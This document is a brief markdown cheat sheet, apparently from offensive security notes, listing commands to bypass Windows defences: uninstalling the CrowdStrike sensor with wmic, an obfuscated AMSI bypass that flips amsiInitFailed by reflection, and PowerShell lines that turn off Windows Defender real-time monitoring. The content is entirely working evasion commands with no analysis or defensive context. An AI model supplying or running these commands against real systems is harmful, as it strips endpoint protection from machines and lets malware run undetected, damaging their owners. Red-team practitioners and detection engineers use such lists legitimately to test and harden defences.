### Bypass CrowdStrike
`wmic product where "description='CrowdStrike Sensor Platform'" Uninstall`

### Bypass AMSI
`powershell [Ref].Assembly.GetType('System.Management.Automation.' + 'A' + 'm' + 's' + 'i' + 'Utils').GetField('a' + 'm' + 's' + 'i' + 'InitFailed','NonPublic,Static').SetValue($null,$true)
`

### Disable Windows Defender:

`powershell Set-MpPreference -DisableRealtimeMonitoring $true`

`C:\Windows\SysNative\WindowsPowerShell\v1.0\powershell.exe Set-MpPreference -DisableRealtimeMonitoring $True`
